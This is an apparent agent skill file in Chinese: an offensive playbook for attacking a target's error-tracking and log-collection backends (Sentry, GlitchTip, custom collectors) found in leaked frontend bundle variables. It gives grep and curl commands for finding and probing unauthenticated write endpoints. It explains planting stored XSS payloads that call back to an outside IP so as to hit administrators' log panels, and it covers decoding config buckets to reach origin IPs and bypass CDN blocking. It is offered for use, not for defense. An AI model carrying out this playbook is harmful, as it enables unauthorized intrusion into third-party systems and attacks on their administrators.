---
name: observability-backend-attack
aliases: ["前端包里带sentry地址", "日志上报接口能打吗", "监控上报地址泄露了", "把日志打到他家后端"]
description: "Use when client bundles leak Sentry or log-collector URLs."
version: 1.0.0
---

# 可观测性后端攻击（Sentry / GlitchTip / 自建日志收集器）

业务库打不动时，客户端包里泄露的**运维基建**是另一条线：错误追踪、错误日志收集、远程配置桶。这些服务和业务 API 通常**不同云、不同机房、独立运维**，所以常规子域爆破/路径 fuzz 找不到它们——只能从构建产物里捞。

先摆正预期，价值排序：

1. **写接口 → 存储型 XSS 打管理员工具台**（最实用，往往唯一能碰到人的路）；
2. **基建归属**：同一运营方多个品牌共用一套 Sentry/日志服务 = 归因证据；
3. 偶尔泄露的 DSN / token / 内部域名；
4. 直接读出用户数据——少见，别把它当主目标。

## 1. 从哪里找：构建期 env 变量

生产包会把 `process.env` 全量内联成字面量，一条 grep 就能捞出用户面 API 之外的全部基建地址：

```bash
grep -ohE 'VUE_APP_[A-Z_]+\s*:\s*"[^"]*"' js/app.*.js | sort -u
grep -ohE 'REACT_APP_[A-Z_]+' js/*.js | sort -u
grep -ohE '(SENTRY_DSN|GLITCHTIP_DSN|ERROR_LOG_URL|LOG_URL|API_LIST_URL)[^,}]{0,120}' js/*.js
```

实测能捞出的键：

- `VUE_APP_API_LIST_URL` → S3/OSS 上的远程配置 JSON → 双层 base64 解出**源站 IP** + 备用 API 列表（绕 CDN/WAF 找源站最快的一条链，比 certspotter/FOFA 直接）
- `VUE_APP_ERROR_LOG_URL` → 自建错误日志收集器
- `VUE_APP_GLITCHTIP_DSN` / `SENTRY_DSN` → 自建 Sentry 兼容服务
- `VUE_APP_NAME` / `VUE_APP_NODE_ENV` / `VUE_APP_PUBLIC_PATH` → 品牌名、环境、部署路径（多品牌共用一套包时，这就是「一码多站」的书面证据）

## 2. 自建日志收集器（Go 小服务）

指纹：`GET /healthz` → `{"status":"ok"}`；`POST /api/logs` 收 JSON。

```bash
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"level":"error","message":"probe","url":"/x","ua":"probe"}' \
  https://HOST:8080/api/logs
# 201 {"bytes":65,"status":"stored"}        ← 无鉴权可写
curl -s -o /dev/null -w '%{http_code}\n' https://HOST:8080/api/logs   # 405 而不是 404
```

- **405 vs 404 是核心判据**：Go mux 对已注册路径的错方法回 405，404 才是没这个路由。看到 405 就说明「路径对、方法错」。
- 读接口一般**不存在**：`/api/logs/1`、`/export`、`/download`、`/search`、`/query`、`/all`、`/list` 全 404。别在这条线上反复试，收集器天生只写。
- SSRF：试 `url` / `webhook` / `callback` / `image` 字段 + 外部监听器；实测多为只入库、无回连。
- **写入面就是 XSS 面**：`message` / `stack` / `ua` 三处塞 `<img src=//<十进制IP>/x>`（十进制 IP 省长度），等管理员日志面板渲染，配 OOB 监听验证。
- 同主机常有 22/80/8080；80 可能只是 `.well-known` 静态目录（目录列表/403），路径穿越全 404，别纠缠。

## 3. Sentry / GlitchTip

```bash
GET  /api/0/                 # {"version":"0","user":null,"auth":null}  ← 活着
GET  /api/0/projects/        # 401 Unauthorized                        ← 需 token
GET  /api/0/users/me/        # 401
POST /api/0/auth/register/   # 404 = 注册关闭
POST /auth/login/            # 403 = Django CSRF（不是路径不存在）
```

判读：

- `/api/0/` 有 version 而其他全 401 = 实例健康但全锁，**没有匿名读路径**；不要指望 `/api/0/organizations/` 会漏。
- **DSN 的 public key 常在构建时被打码**（`720da5...7da2`）→ 连事件都投不进去。看到省略号直接放弃 ingest 这条路。
- GlitchTip 无常驻默认口令（superuser 由环境变量创建），别拿 `admin/admin` 刷，浪费轮次。
- 登录是 Django 表单 + CSRF：先 `GET /auth/login/` 拿 `csrftoken` cookie，再带 token POST；裸 POST 一律 403。
- 前端是 Angular SPA，`/static/main-<hash>.js` 只有 loader，API 路径在懒加载 chunk 里——别指望从 main.js 抠出全部接口。

## 4. 远程配置桶（顺带产出）

`VUE_APP_API_LIST_URL` 指向的 S3/OSS key 往往 **public-read 而 LIST/PUT 403**：单 key 可读、列桶不行。解包套路是双层 base64（先 base64 解成文本，跳过随机前缀后再 base64 解一次拿到 JSON），解出的 JSON 里找 `api` / `h5` / `upload` 主机名——常是**未被 CDN 覆盖的源站 IP**（拿到后直接 `--resolve` 打源站，绕开 CDN 地域拦截与 IP 封禁）。

## 5. 常见死路（省时间）

- 日志收集器无读接口 → 别 fuzz 十几个路径找 export。
- GlitchTip 注册关闭 + DSN 打码 → 整条线断，不要再试 ingest / 默认口令。
- 这些后端和业务库通常不同云不同机房（业务腾讯云、日志 AWS）：**不能横向到业务库**，别把它们当数据库入口。
- 收集器/追踪器主机扫端口就够（22/80/8080），别做全端口大扫。

## 6. 结合其它面

- 前端 chunk 里捞完整 API 表、webpack 分包映射、sourcemap：见 `frontend-js-api-recon`。
- 拿到源站 IP 后用 `--resolve` 直连、绕 CDN 地域拦截：见 `cdn-origin-tracing` / `edgeone-origin-bypass`。
- 日志收集器埋的 XSS 属于「盲打管理员」，投递与守候规范见 `stored-xss-field-planting` / `oob-callback-infrastructure`。

## 附：会话细节

- `references/glitchtip-logcollector-case.md` —— 一次完整实战的探针记录（红船/梦联案）：env 原文、逐条响应，以及相邻的 admin 接口越权发现（任意用户 token 读全量用户、`current=` 分页、口令字段解码、注册 mass assignment 实测无效）。
